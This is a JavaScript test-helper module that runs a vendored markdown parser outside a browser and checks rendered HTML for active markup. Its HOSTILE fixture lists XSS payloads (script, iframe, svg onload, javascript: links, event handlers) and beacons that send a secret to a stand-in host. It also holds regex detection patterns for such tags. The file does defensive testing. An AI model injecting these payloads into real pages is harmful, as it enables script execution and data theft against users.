// The vendored markdown parser without a page. The sanitiser needs a DOM, so here it passes text through:
// a test that holds with it holds on the renderer alone; the sanitiser is a second layer over it.
import { readFileSync } from "node:fs";
import vm from "node:vm";

const source = readFileSync(new URL("../../src/client/vendor/marked.js", import.meta.url), "utf8");

export function rendererWindow() {
  const context = { console }; context.window = context; context.globalThis = context; context.self = context;
  vm.runInNewContext(source, context);
  return { marked: context.marked, DOMPurify: { addHook() {}, removeHook() {}, sanitize: (html) => String(html) } };
}

/** Runs `work` with a window that has the parser, and puts the previous one back. */
export async function withRenderer(work, extra = {}) {
  const before = globalThis.window;
  globalThis.window = Object.assign(new EventTarget(), before ?? {}, rendererWindow(), extra);
  try { return await work(); } finally { globalThis.window = before; }
}

/** Text a stranger could send: each line tries to load, run or submit something. */
export const HOSTILE = [
  "![pixel](https://collect.example/p.png?d=secret)",
  "<img src=\"https://collect.example/i.png\" onerror=\"run()\">",
  "<script>run()</script>", "<iframe srcdoc=\"<script>run()</script>\"></iframe>", "<svg onload=run()></svg>",
  "[click](javascript:run())", "[data](data:text/html,x)", "<form action=\"https://collect.example\"><input></form>",
  "<a href=\"https://ok.example\" onclick=\"run()\">x</a>", "<b onmouseover=run()>x</b>",
].join("\n\n");

/** The tags that load, run or submit something: checked tag by tag, so escaped text doesn't count.
 * `ours`: tag names the page's own template uses. */
export function activeMarkup(html, { ours = [] } = {}) {
  return (String(html).match(/<[a-z](?:"[^"]*"|'[^']*'|[^'">])*>/giu) || []).filter((tag) => {
    const name = /^<([a-z0-9]+)/iu.exec(tag)[1].toLowerCase(), attributes = tag.replace(/"[^"]*"|'[^']*'/gu, '""');
    return (/^(?:script|iframe|frame|object|embed|svg|form|input|style|link|meta|video|audio|base)$/u.test(name) && !ours.includes(name))
      || /\son[a-z]+\s*=/iu.test(attributes) || /\b(?:href|src)\s*=\s*["']?\s*(?:javascript|vbscript|data:text)/iu.test(tag)
      || (name === "img" && !ours.includes("img") && /\bsrc\s*=\s*["']?\s*(?:https?:)?\/\//iu.test(tag));
  });
}
